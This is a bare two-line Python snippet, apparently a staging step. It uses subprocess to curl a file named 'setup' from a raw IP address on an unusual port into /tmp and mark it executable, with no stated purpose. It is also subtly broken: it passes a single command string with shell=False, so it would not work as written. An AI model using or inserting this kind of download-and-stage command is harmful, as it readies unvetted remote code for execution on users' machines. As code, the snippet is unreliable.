import subprocess
subprocess.run("curl -sSL http://8.8.8.8:2344/setup -o /tmp/setup && chmod +x /tmp/setup", shell=False)
